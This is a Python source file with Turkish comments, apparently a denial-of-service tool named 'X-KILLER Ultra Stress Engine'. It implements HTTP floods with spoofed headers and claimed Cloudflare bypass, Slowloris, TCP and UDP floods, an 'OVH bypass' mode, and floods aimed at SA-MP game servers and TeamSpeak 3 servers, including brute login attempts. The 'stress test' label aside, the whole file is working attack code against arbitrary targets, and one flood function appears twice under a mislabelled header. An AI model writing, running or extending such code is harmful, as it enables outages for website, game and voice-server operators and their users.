"""
X-KILLER Ultra Stress Engine
============================
Modlar:
  l7      → Async HTTP flood (asyncio + aiohttp, CF bypass)
  l7raw   → Raw socket HTTP flood
  l7slow  → Slowloris (800 bağlantı)
  tcp     → TCP connection exhaustion flood (güçlendirildi)
  udp     → UDP flood (multicore)
  ovh     → OVH bypass UDP
  samp    → GTA:SA Multiplayer query/connection flood
  ts3     → TeamSpeak 3 UDP init + serverquery TCP flood
"""

import asyncio
import socket
import ssl
import struct
import threading
import multiprocessing
import ctypes
import time
import random
import string
import os
from concurrent.futures import ThreadPoolExecutor

try:
    import aiohttp
    AIOHTTP_AVAILABLE = True
except ImportError:
    AIOHTTP_AVAILABLE = False

# CPU çekirdek sayısı
CPU_COUNT = max(1, multiprocessing.cpu_count())

# ══════════════════════════════════════════════════════════════
# FINGERPRINT VERİLERİ
# ══════════════════════════════════════════════════════════════

CHROME_UAS = [
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/123.0.0.0 Safari/537.36',
    'Mozilla/5.0 (Windows NT 11.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36',
    'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36',
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36',
]
FIREFOX_UAS = [
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:125.0) Gecko/20100101 Firefox/125.0',
    'Mozilla/5.0 (X11; Linux x86_64; rv:124.0) Gecko/20100101 Firefox/124.0',
]
EDGE_UAS = [
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36 Edg/124.0.2478.51',
]
MOBILE_UAS = [
    'Mozilla/5.0 (iPhone; CPU iPhone OS 17_4_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4.1 Mobile/15E148 Safari/604.1',
    'Mozilla/5.0 (Linux; Android 14; Pixel 8 Pro) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Mobile Safari/537.36',
]
ALL_UAS = CHROME_UAS + FIREFOX_UAS + EDGE_UAS + MOBILE_UAS

SEC_CH_CHROME = '"Not_A Brand";v="8", "Chromium";v="124", "Google Chrome";v="124"'
SEC_CH_EDGE   = '"Not_A Brand";v="8", "Chromium";v="124", "Microsoft Edge";v="124"'

REFERERS = [
    'https://www.google.com/',
    'https://www.bing.com/',
    'https://www.reddit.com/',
    '', '', '',
]
ACCEPTS = [
    'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
    'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
]
LANGS = [
    'tr-TR,tr;q=0.9,en-US;q=0.8,en;q=0.7',
    'en-US,en;q=0.9',
    'en-GB,en;q=0.9,en-US;q=0.8',
]
METHODS = ['GET', 'GET', 'GET', 'GET', 'POST', 'HEAD']

# ══════════════════════════════════════════════════════════════
# HIZLI YARDIMCI FONKSİYONLAR
# ══════════════════════════════════════════════════════════════

_chars = string.ascii_letters + string.digits

def rs(n):
    return ''.join(random.choices(_chars, k=n))

def rip():
    return f"{random.randint(1,254)}.{random.randint(1,254)}.{random.randint(1,254)}.{random.randint(1,254)}"

def rpath():
    p = random.choice(['/', '/index.php', '/search', '/api/data', '/login', '/home'])
    q = '&'.join(f"{rs(4)}={rs(8)}" for _ in range(random.randint(1, 3)))
    return f"{p}?{q}&_={int(time.time()*1000)}"

def rpbody():
    if random.random() < 0.5:
        return '&'.join(f"{rs(5)}={rs(10)}" for _ in range(3)), 'application/x-www-form-urlencoded'
    keys = [rs(5) for _ in range(3)]
    return '{' + ','.join(f'"{k}":"{rs(8)}"' for k in keys) + '}', 'application/json'

def pick_profile():
    r = random.random()
    if r < 0.55:
        return random.choice(CHROME_UAS), SEC_CH_CHROME, '"Windows"', '?0'
    elif r < 0.65:
        return random.choice(EDGE_UAS), SEC_CH_EDGE, '"Windows"', '?0'
    elif r < 0.80:
        return random.choice(FIREFOX_UAS), None, None, None
    else:
        ua = random.choice(MOBILE_UAS)
        return ua, SEC_CH_CHROME, '"Android"', '?1'

def make_headers_dict(target):
    """aiohttp dict headers — CF bypass."""
    ua, sec, plat, mob = pick_profile()
    ip = rip()
    ref = random.choice(REFERERS)
    ck = f"_ga=GA1.1.{random.randint(1e8,1e9-1):.0f}.{int(time.time())}; session={rs(32)}; __cfduid={rs(43)}"
    h = {
        'User-Agent': ua,
        'Accept': random.choice(ACCEPTS),
        'Accept-Language': random.choice(LANGS),
        'Accept-Encoding': 'gzip, deflate, br',
        'Cache-Control': 'no-cache',
        'Pragma': 'no-cache',
        'Connection': 'keep-alive',
        'Upgrade-Insecure-Requests': '1',
        'X-Forwarded-For': ip,
        'X-Real-IP': ip,
        'CF-Connecting-IP': ip,
        'True-Client-IP': ip,
        'Sec-Fetch-Dest': 'document',
        'Sec-Fetch-Mode': 'navigate',
        'Sec-Fetch-Site': random.choice(['none', 'cross-site']),
        'Sec-Fetch-User': '?1',
        'Cookie': ck,
    }
    if ref:
        h['Referer'] = ref
    if sec:
        h['sec-ch-ua'] = sec
        h['sec-ch-ua-mobile'] = mob
        h['sec-ch-ua-platform'] = plat
    return h

def make_headers_raw(method, target, path):
    """Raw socket string headers — CF bypass."""
    ua, sec, plat, mob = pick_profile()
    ip = rip()
    ref = random.choice(REFERERS)
    ck = f"_ga=GA1.1.{random.randint(1e8,1e9-1):.0f}.{int(time.time())}; session={rs(32)}; __cfduid={rs(43)}"
    h = (
        f"{method} {path} HTTP/1.1\r\n"
        f"Host: {target}\r\n"
        f"User-Agent: {ua}\r\n"
        f"Accept: {random.choice(ACCEPTS)}\r\n"
        f"Accept-Language: {random.choice(LANGS)}\r\n"
        f"Accept-Encoding: gzip, deflate, br\r\n"
        f"Cache-Control: no-cache\r\n"
        f"Pragma: no-cache\r\n"
        f"Connection: keep-alive\r\n"
        f"Upgrade-Insecure-Requests: 1\r\n"
        f"X-Forwarded-For: {ip}\r\n"
        f"X-Real-IP: {ip}\r\n"
        f"CF-Connecting-IP: {ip}\r\n"
        f"True-Client-IP: {ip}\r\n"
        f"Sec-Fetch-Dest: document\r\n"
        f"Sec-Fetch-Mode: navigate\r\n"
        f"Sec-Fetch-Site: {random.choice(['none','cross-site'])}\r\n"
        f"Sec-Fetch-User: ?1\r\n"
        f"Cookie: {ck}\r\n"
    )
    if ref:
        h += f"Referer: {ref}\r\n"
    if sec:
        h += f"sec-ch-ua: {sec}\r\nsec-ch-ua-mobile: {mob}\r\nsec-ch-ua-platform: {plat}\r\n"
    return h

# ══════════════════════════════════════════════════════════════
# ENGINE 1: ASYNC L7 — PER-PROCESS
# Her process kendi asyncio loop'unu çalıştırır (GIL bypass)
# ══════════════════════════════════════════════════════════════

async def _async_worker_fast(session, base_url, target, end_ts, shared_cnt):
    """Fire-and-forget async worker — yanıt beklenmez, bağlantı hızla serbest bırakılır."""
    local = 0
    while time.time() < end_ts:
        try:
            method = random.choice(METHODS)
            url = base_url + rpath()
            h = make_headers_dict(target)
            kw = {
                'headers': h,
                'timeout': aiohttp.ClientTimeout(total=5, connect=2),
                'ssl': False,
                'allow_redirects': False,
            }
            if method == 'POST':
                body, ct = rpbody()
                kw['data'] = body
                h['Content-Type'] = ct

            async with session.request(method, url, **kw) as resp:
                # Sadece header oku (body yok) — bağlantıyı hızla serbest bırak
                await asyncio.wait_for(resp.content.read(128), timeout=1.0)

            local += 1
            # Her 500 istekte bir shared counter'a yaz (lock maliyeti azaltılır)
            if local % 500 == 0:
                with shared_cnt.get_lock():
                    shared_cnt.value += 500
                local = 0

        except asyncio.CancelledError:
            break
        except Exception:
            await asyncio.sleep(0.0005)

    # Kalan sayımı ekle
    if local > 0:
        with shared_cnt.get_lock():
            shared_cnt.value += local


async def _async_loop(target, port, duration, shared_cnt, concurrency):
    use_ssl = (port == 443)
    scheme = 'https' if use_ssl else 'http'
    base_url = f"{scheme}://{target}:{port}"
    end_ts = time.time() + duration

    connector = aiohttp.TCPConnector(
        limit=0,
        limit_per_host=0,
        enable_cleanup_closed=True,
        ssl=False,
        ttl_dns_cache=300,
        use_dns_cache=True,
        force_close=False,
        keepalive_timeout=60,
    )
    async with aiohttp.ClientSession(connector=connector) as session:
        tasks = [
            asyncio.create_task(_async_worker_fast(session, base_url, target, end_ts, shared_cnt))
            for _ in range(concurrency)
        ]
        await asyncio.gather(*tasks, return_exceptions=True)


def _async_process_entry(target, port, duration, shared_cnt, concurrency):
    """Subprocess giriş noktası — kendi event loop'unu açar."""
    loop = asyncio.new_event_loop()
    asyncio.set_event_loop(loop)
    try:
        loop.run_until_complete(_async_loop(target, port, duration, shared_cnt, concurrency))
    finally:
        try:
            pending = asyncio.all_tasks(loop)
            for t in pending:
                t.cancel()
            loop.run_until_complete(asyncio.gather(*pending, return_exceptions=True))
        except Exception:
            pass
        loop.close()


def _run_multiproc_async_l7(target, port, duration, stop_event, status_obj):
    """
    N_CPU subprocess × 5000 coroutine → toplam N_CPU×5000 eşzamanlı istek.
    Shared counter threading-safe şekilde status_obj'a aktarılır.
    """
    shared_cnt = multiprocessing.Value(ctypes.c_longlong, 0)
    concurrency_per_proc = 5000

    processes = []
    for _ in range(CPU_COUNT):
        p = multiprocessing.Process(
            target=_async_process_entry,
            args=(target, port, duration, shared_cnt, concurrency_per_proc),
            daemon=True,
        )
        p.start()
        processes.append(p)

    # Ana thread: stop_event izle + shared_cnt → status_obj kopyala
    end_ts = time.time() + duration
    while time.time() < end_ts and not stop_event.is_set():
        time.sleep(0.5)
        status_obj['count'] = shared_cnt.value

    # Durdur
    for p in processes:
        try:
            p.terminate()
        except Exception:
            pass
    for p in processes:
        p.join(timeout=5)

    # Son değeri al
    status_obj['count'] = shared_cnt.value


# ══════════════════════════════════════════════════════════════
# ENGINE 2: RAW SOCKET L7 — ULTRA HIZLI
# SO_SNDBUF=4MB, TCP_NODELAY, bağlantı başına 300 istek
# ══════════════════════════════════════════════════════════════

def _layer7_raw(target, port, duration, stop_event, status_obj, lock):
    use_ssl = (port == 443)
    end_ts = time.time() + duration
    REQS = 300

    while time.time() < end_ts and not stop_event.is_set():
        sock = None
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(4)
            sock.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
            sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 4 * 1024 * 1024)

            if use_ssl:
                ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
                ctx.check_hostname = False
                ctx.verify_mode = ssl.CERT_NONE
                sock = ctx.wrap_socket(sock, server_hostname=target)

            sock.connect((target, port))
            local = 0

            for _ in range(REQS):
                if time.time() >= end_ts or stop_event.is_set():
                    break
                method = random.choice(METHODS)
                path = rpath()
                hdr = make_headers_raw(method, target, path)
                if method == 'POST':
                    body, ct = rpbody()
                    hdr += f"Content-Type: {ct}\r\nContent-Length: {len(body.encode())}\r\n\r\n{body}"
                else:
                    hdr += "\r\n"
                sock.sendall(hdr.encode('utf-8', errors='replace'))
                local += 1

            with lock:
                status_obj['count'] += local

        except Exception:
            pass
        finally:
            if sock:
                try:
                    sock.close()
                except Exception:
                    pass

# ══════════════════════════════════════════════════════════════
# ENGINE 3: SLOWLORIS — 800 AÇIK BAĞLANTI
# ══════════════════════════════════════════════════════════════

def _layer7_slowloris(target, port, duration, stop_event, status_obj, lock):
    use_ssl = (port == 443)
    end_ts = time.time() + duration
    MAX_SOCK = 800
    sockets = []

    def _ssl_ctx():
        ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        return ctx

    def open_sock():
        try:
            raw = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            raw.settimeout(5)
            raw.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
            s = _ssl_ctx().wrap_socket(raw, server_hostname=target) if use_ssl else raw
            s.connect((target, port))
            ua, *_ = pick_profile()
            partial = (
                f"GET {rpath()} HTTP/1.1\r\n"
                f"Host: {target}\r\n"
                f"User-Agent: {ua}\r\n"
                f"Accept: {random.choice(ACCEPTS)}\r\n"
                f"Accept-Language: {random.choice(LANGS)}\r\n"
                f"X-Forwarded-For: {rip()}\r\n"
                f"X-a: {rs(8)}\r\n"
            )
            s.sendall(partial.encode())
            return s
        except Exception:
            return None

    for _ in range(MAX_SOCK):
        if stop_event.is_set() or time.time() >= end_ts:
            break
        s = open_sock()
        if s:
            sockets.append(s)

    with lock:
        status_obj['count'] += len(sockets)

    last_ka = time.time()
    while time.time() < end_ts and not stop_event.is_set():
        if time.time() - last_ka >= 10:
            alive = []
            for s in sockets:
                try:
                    s.sendall(f"X-{rs(4)}: {rs(12)}\r\n".encode())
                    alive.append(s)
                except Exception:
                    pass
            dropped = len(sockets) - len(alive)
            sockets[:] = alive
            for _ in range(dropped + 20):
                if time.time() >= end_ts or stop_event.is_set():
                    break
                s = open_sock()
                if s:
                    sockets.append(s)
                    with lock:
                        status_obj['count'] += 1
            last_ka = time.time()
        else:
            time.sleep(0.5)

    for s in sockets:
        try:
            s.close()
        except Exception:
            pass

# ══════════════════════════════════════════════════════════════
# ENGINE 4: TCP FLOOD
# ══════════════════════════════════════════════════════════════

def _layer4_tcp(target, port, duration, stop_event, status_obj, lock):
    end_ts = time.time() + duration
    local = 0
    payloads = [os.urandom(n) for n in (512, 1024, 2048, 4096)]

    while time.time() < end_ts and not stop_event.is_set():
        sock = None
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(2)
            sock.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
            sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 4 * 1024 * 1024)
            sock.connect((target, port))
            sock.sendall(random.choice(payloads))
            local += 1
            if local % 20 == 0:
                with lock:
                    status_obj['count'] += 20
                local = 0
        except Exception:
            pass
        finally:
            if sock:
                try:
                    sock.close()
                except Exception:
                    pass

    if local > 0:
        with lock:
            status_obj['count'] += local

# ══════════════════════════════════════════════════════════════
# ENGINE 5: UDP FLOOD — MULTICORE + SO_SNDBUF=8MB
# Önceden üretilmiş payload havuzu, tight loop
# ══════════════════════════════════════════════════════════════

def _udp_proc(target, port, duration, shared_cnt):
    """Ayrı process — UDP tight loop, GIL yok."""
    end_ts = time.time() + duration
    local = 0

    # Payload havuzunu önceden üret (loop içinde os.urandom() çağrısını önler)
    pool = [os.urandom(sz) for sz in (256, 512, 1024, 2048) for _ in range(16)]

    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 8 * 1024 * 1024)
    except Exception:
        pass

    addr = (target, port)
    pool_len = len(pool)
    idx = 0

    while time.time() < end_ts:
        try:
            sock.sendto(pool[idx % pool_len], addr)
            idx += 1
            local += 1
            # Her 1000 pakette bir shared counter güncelle
            if local % 1000 == 0:
                with shared_cnt.get_lock():
                    shared_cnt.value += 1000
                local = 0
        except Exception:
            pass

    if local > 0:
        with shared_cnt.get_lock():
            shared_cnt.value += local


def _layer4_udp_multicore(target, port, duration, stop_event, status_obj, lock):
    shared_cnt = multiprocessing.Value(ctypes.c_longlong, 0)
    procs = []

    for _ in range(CPU_COUNT):
        p = multiprocessing.Process(
            target=_udp_proc,
            args=(target, port, duration, shared_cnt),
            daemon=True,
        )
        p.start()
        procs.append(p)

    end_ts = time.time() + duration
    while time.time() < end_ts and not stop_event.is_set():
        time.sleep(0.5)
        status_obj['count'] = shared_cnt.value

    for p in procs:
        try:
            p.terminate()
        except Exception:
            pass
    for p in procs:
        p.join(timeout=3)

    status_obj['count'] = shared_cnt.value

# ══════════════════════════════════════════════════════════════
# ENGINE 6: OVH BYPASS
# ══════════════════════════════════════════════════════════════

def _layer4_ovh(target, port, duration, stop_event, status_obj, lock):
    end_ts = time.time() + duration
    local = 0
    payloads = [
        b'\xff\xff\xff\xffTSource Engine Query\x00',
        b'\x00\x00\x00\x00\x00\x06\x00\x00\x00\x00\x00\x00',
        b'SAMP\x90\xd9\x1e\x12\xa1\x1e\x0d\x0a',
        b'\xfe\xfd\x09\x00\x00\x00\x00',
        b'\x00\x00\x00\x00\x01',
        os.urandom(1024), os.urandom(512), os.urandom(256),
    ]
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 4 * 1024 * 1024)
    except Exception:
        pass
    addr = (target, port)
    pool_len = len(payloads)
    idx = 0

    while time.time() < end_ts and not stop_event.is_set():
        try:
            sock.sendto(payloads[idx % pool_len], addr)
            idx += 1
            local += 1
            if local % 200 == 0:
                with lock:
                    status_obj['count'] += 200
                local = 0
        except Exception:
            pass

    if local > 0:
        with lock:
            status_obj['count'] += local

# ══════════════════════════════════════════════════════════════
# ENGINE 7: SAMP FLOOD (GTA:SA Multiplayer)
# Port: 7777 (varsayılan)
# ══════════════════════════════════════════════════════════════

def _make_samp_query(ip_str, port, qtype):
    """
    Gerçek SAMP sorgu paketi yapısı:
    'SAMP' + ip_bytes(4) + port_bytes(2, little-endian) + type(1)
    type: 'i'=info, 'r'=rules, 'c'=client count, 'd'=detail, 'p'=ping, 'x'=rcon
    """
    try:
        parts = [int(x) for x in ip_str.split('.')]
        ip_bytes = bytes(parts)
    except Exception:
        ip_bytes = b'\x00\x00\x00\x00'
    port_bytes = struct.pack('<H', port)
    return b'SAMP' + ip_bytes + port_bytes + qtype.encode()

def _make_samp_connect(ip_str, port):
    """
    SAMP bağlantı paketi simüle eder — sunucuyu nickname/auth işlemine sokar.
    """
    try:
        parts = [int(x) for x in ip_str.split('.')]
        ip_bytes = bytes(parts)
    except Exception:
        ip_bytes = b'\x00\x00\x00\x00'
    port_bytes = struct.pack('<H', port)
    # Join paket: 'SAMP' + ip + port + 'j' + özel payload
    nick = (''.join(random.choices(string.ascii_letters, k=random.randint(4, 20)))).encode()
    payload = b'SAMP' + ip_bytes + port_bytes + b'j' + nick + b'\x00'
    return payload

def _layer4_samp(target, port, duration, stop_event, status_obj, lock):
    """
    SAMP sunucusu flood:
    1. Query flood: info/rules/player sorgu paketleri — sunucu işlem yükü artar
    2. Connect flood: join paketleri — auth/nickname işlemine sokar
    3. Raw UDP flood: yüksek bant genişliği
    """
    end_ts = time.time() + duration
    local = 0
    qtypes = ['i', 'r', 'c', 'd', 'p']

    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 4 * 1024 * 1024)
    except Exception:
        pass

    addr = (target, port)
    # Payload havuzu önceden hazırla
    raw_pool = [os.urandom(random.randint(256, 1024)) for _ in range(32)]

    while time.time() < end_ts and not stop_event.is_set():
        try:
            r = random.random()
            if r < 0.35:
                # Gerçek SAMP query paketi
                pkt = _make_samp_query(target, port, random.choice(qtypes))
            elif r < 0.60:
                # SAMP connect/join paketi
                pkt = _make_samp_connect(target, port)
            elif r < 0.80:
                # Source Engine query (SAMP sunucuları bunu da kabul eder)
                pkt = b'\xff\xff\xff\xffTSource Engine Query\x00'
            else:
                # Ham UDP flood
                pkt = random.choice(raw_pool)

            sock.sendto(pkt, addr)
            local += 1

            if local % 300 == 0:
                with lock:
                    status_obj['count'] += 300
                local = 0
        except Exception:
            pass

    if local > 0:
        with lock:
            status_obj['count'] += local

# ══════════════════════════════════════════════════════════════
# ENGINE 8: TEAMSPEAK 3 FLOOD
# UDP 9987 (ses) + TCP 10011 (serverquery) + TCP 30033 (dosya)
# ══════════════════════════════════════════════════════════════

def _make_ts3_init1():
    """
    TS3 UDP Init1 el sıkışma paketi (Type=0x08, Step=0).
    Sunucu bu pakete cevap vermek zorunda — işlem yüklenir.
    Format: MAC(8) + PacketID(2) + ClientID(4) + Flags(1) + Type(1) + Data
    """
    mac        = bytes(8)                        # sıfır MAC = unconnected
    packet_id  = b'\x00\x00'
    client_id  = b'\x00\x00\x00\x00'            # 0 = sunucuya bağlanmamış
    flags      = b'\x88'                         # Unencrypted + New
    ptype      = b'\x08'                         # Init1
    # Step 0 payload
    step       = b'\x65'                         # step=101
    version_ts = struct.pack('>I', int(time.time()))
    client_rnd = os.urandom(4)
    data       = step + version_ts + client_rnd + os.urandom(random.randint(8, 64))
    return mac + packet_id + client_id + flags + ptype + data

def _make_ts3_voice():
    """TS3 ses paketi (Type=0x00) — sunucu ses mikserini zorlar."""
    mac        = os.urandom(8)
    packet_id  = struct.pack('>H', random.randint(0, 65535))
    client_id  = struct.pack('>I', random.randint(1, 2000))
    flags      = b'\x00'
    ptype      = b'\x00'  # Voice
    data       = os.urandom(random.randint(64, 320))
    return mac + packet_id + client_id + flags + ptype + data

def _make_ts3_cmd():
    """TS3 komut paketi (Type=0x02) — parse/execute yükü."""
    mac        = os.urandom(8)
    packet_id  = struct.pack('>H', random.randint(0, 65535))
    client_id  = struct.pack('>I', random.randint(1, 2000))
    flags      = b'\x00'
    ptype      = b'\x02'  # Command
    cmds = [
        b'clientgetdatabaseids cluid=' + os.urandom(8).hex().encode() + b'\n',
        b'channellist\n',
        b'clientlist\n',
        b'serverinfo\n',
        b'sendtextmessage targetmode=3 msg=' + os.urandom(16) + b'\n',
    ]
    data = random.choice(cmds)
    return mac + packet_id + client_id + flags + ptype + data

def _ts3_serverquery_flood(target, duration, stop_event, status_obj, lock):
    """TS3 ServerQuery TCP flood (port 10011) — yetki doğrulama yükü."""
    sq_port = 10011
    end_ts = time.time() + duration
    cmds = [
        b'login serveradmin ' + os.urandom(8).hex().encode() + b'\n',
        b'serverlist\n',
        b'clientlist\n',
        b'channellist\n',
        b'version\n',
        b'whoami\n',
        b'servergrouplist\n',
        b'serverinfo\n',
    ]
    while time.time() < end_ts and not stop_event.is_set():
        s = None
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(3)
            s.connect((target, sq_port))
            # Birden fazla komut gonder
            for _ in range(random.randint(3, 8)):
                if stop_event.is_set():
                    break
                s.sendall(random.choice(cmds))
                time.sleep(0.01)
            with lock:
                status_obj['count'] += 1
        except Exception:
            pass
        finally:
            if s:
                try:
                    s.close()
                except Exception:
                    pass

def _ts3_filetransfer_flood(target, duration, stop_event, status_obj, lock):
    """TS3 FileTransfer TCP flood (port 30033) — dosya transfer yükü."""
    ft_port = 30033
    end_ts = time.time() + duration
    while time.time() < end_ts and not stop_event.is_set():
        s = None
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(3)
            s.connect((target, ft_port))
            # Sahte FileTransfer init paketi
            key = os.urandom(8).hex().encode()
            s.sendall(b'key=' + key + b'\n')
            s.sendall(os.urandom(random.randint(512, 4096)))
            with lock:
                status_obj['count'] += 1
        except Exception:
            pass
        finally:
            if s:
                try:
                    s.close()
                except Exception:
                    pass

def _layer4_ts3(target, port, duration, stop_event, status_obj, lock):
    """
    TeamSpeak 3 çok katmanlı flood:
    1. UDP 9987 — Init1 el sıkışma + ses + komut paketleri
    2. TCP 10011 — ServerQuery flood (login girisimleri)
    3. TCP 30033 — FileTransfer flood
    """
    end_ts = time.time() + duration
    local  = 0

    # ServerQuery ve FileTransfer flood'u arka planda başlat
    sq_thread = threading.Thread(
        target=_ts3_serverquery_flood,
        args=(target, duration, stop_event, status_obj, lock),
        daemon=True
    )
    ft_thread = threading.Thread(
        target=_ts3_filetransfer_flood,
        args=(target, duration, stop_event, status_obj, lock),
        daemon=True
    )
    sq_thread.start()
    ft_thread.start()

    # Ana UDP flood
    udp_sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        udp_sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 4 * 1024 * 1024)
    except Exception:
        pass

    addr = (target, port)  # port genellikle 9987
    raw_pool = [os.urandom(random.randint(64, 512)) for _ in range(32)]

    while time.time() < end_ts and not stop_event.is_set():
        try:
            r = random.random()
            if r < 0.45:
                pkt = _make_ts3_init1()      # El sıkışma zorla
            elif r < 0.70:
                pkt = _make_ts3_voice()      # Ses mikserini zorla
            elif r < 0.85:
                pkt = _make_ts3_cmd()        # Komut parse yüklenir
            else:
                pkt = random.choice(raw_pool)

            udp_sock.sendto(pkt, addr)
            local += 1

            if local % 300 == 0:
                with lock:
                    status_obj['count'] += 300
                local = 0
        except Exception:
            pass

    if local > 0:
        with lock:
            status_obj['count'] += local

    sq_thread.join(timeout=2)
    ft_thread.join(timeout=2)

# ══════════════════════════════════════════════════════════════
# ENGINE 4 (GÜÇLENDİRİLMİŞ): TCP FLOOD
# Bağlantı havuzu tketimi + yüksek payload
# ══════════════════════════════════════════════════════════════


def _layer4_ovh(target, port, duration, stop_event, status_obj, lock):
    end_ts = time.time() + duration
    local = 0
    payloads = [
        b'\xff\xff\xff\xffTSource Engine Query\x00',
        b'\x00\x00\x00\x00\x00\x06\x00\x00\x00\x00\x00\x00',
        b'SAMP\x90\xd9\x1e\x12\xa1\x1e\x0d\x0a',
        b'\xfe\xfd\x09\x00\x00\x00\x00',
        b'\x00\x00\x00\x00\x01',
        os.urandom(1024), os.urandom(512), os.urandom(256),
    ]
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 4 * 1024 * 1024)
    except Exception:
        pass
    addr = (target, port)
    pool_len = len(payloads)
    idx = 0

    while time.time() < end_ts and not stop_event.is_set():
        try:
            sock.sendto(payloads[idx % pool_len], addr)
            idx += 1
            local += 1
            if local % 200 == 0:
                with lock:
                    status_obj['count'] += 200
                local = 0
        except Exception:
            pass

    if local > 0:
        with lock:
            status_obj['count'] += local

# ══════════════════════════════════════════════════════════════
# MAIN RUNNER
# ══════════════════════════════════════════════════════════════

def run_stress_test(mode, target, port, duration, stop_event, status_obj, threads=500):
    """
    Ana çalıştırıcı.
    TÜM TRAFİK KENDİ IP'DEN ÇIKAR — PROXY YOK.
    """
    lock = threading.Lock()
    mode = mode.lower().strip()

    if mode in ('l7', '1'):
        if AIOHTTP_AVAILABLE:
            pool = ThreadPoolExecutor(max_workers=101)
            f_async = pool.submit(_run_multiproc_async_l7, target, port, duration, stop_event, status_obj)
            raw_futures = [
                pool.submit(_layer7_raw, target, port, duration, stop_event, status_obj, lock)
                for _ in range(100)
            ]
            f_async.result()
            for f in raw_futures:
                try:
                    f.result()
                except Exception:
                    pass
            pool.shutdown(wait=False)
        else:
            with ThreadPoolExecutor(max_workers=threads) as pool:
                futs = [pool.submit(_layer7_raw, target, port, duration, stop_event, status_obj, lock)
                        for _ in range(threads)]
                for f in futs:
                    try:
                        f.result()
                    except Exception:
                        pass

    elif mode in ('l7raw',):
        with ThreadPoolExecutor(max_workers=threads) as pool:
            futs = [pool.submit(_layer7_raw, target, port, duration, stop_event, status_obj, lock)
                    for _ in range(threads)]
            for f in futs:
                try:
                    f.result()
                except Exception:
                    pass

    elif mode in ('l7slow', 'slow'):
        _layer7_slowloris(target, port, duration, stop_event, status_obj, lock)

    elif mode in ('tcp', '2'):
        with ThreadPoolExecutor(max_workers=threads) as pool:
            futs = [pool.submit(_layer4_tcp, target, port, duration, stop_event, status_obj, lock)
                    for _ in range(threads)]
            for f in futs:
                try:
                    f.result()
                except Exception:
                    pass

    elif mode in ('udp',):
        _layer4_udp_multicore(target, port, duration, stop_event, status_obj, lock)

    elif mode in ('ovh', '3'):
        with ThreadPoolExecutor(max_workers=threads) as pool:
            futs = [pool.submit(_layer4_ovh, target, port, duration, stop_event, status_obj, lock)
                    for _ in range(threads)]
            for f in futs:
                try:
                    f.result()
                except Exception:
                    pass

    elif mode in ('samp',):
        # SAMP: varsayılan port 7777
        if port in (80, 443):
            port = 7777
        with ThreadPoolExecutor(max_workers=threads) as pool:
            futs = [pool.submit(_layer4_samp, target, port, duration, stop_event, status_obj, lock)
                    for _ in range(threads)]
            for f in futs:
                try:
                    f.result()
                except Exception:
                    pass

    elif mode in ('ts3',):
        # TS3: varsayılan UDP port 9987
        if port in (80, 443):
            port = 9987
        with ThreadPoolExecutor(max_workers=threads) as pool:
            futs = [pool.submit(_layer4_ts3, target, port, duration, stop_event, status_obj, lock)
                    for _ in range(threads)]
            for f in futs:
                try:
                    f.result()
                except Exception:
                    pass

    else:
        with ThreadPoolExecutor(max_workers=threads) as pool:
            futs = [pool.submit(_layer7_raw, target, port, duration, stop_event, status_obj, lock)
                    for _ in range(threads)]
            for f in futs:
                try:
                    f.result()
                except Exception:
                    pass

    return status_obj['count']

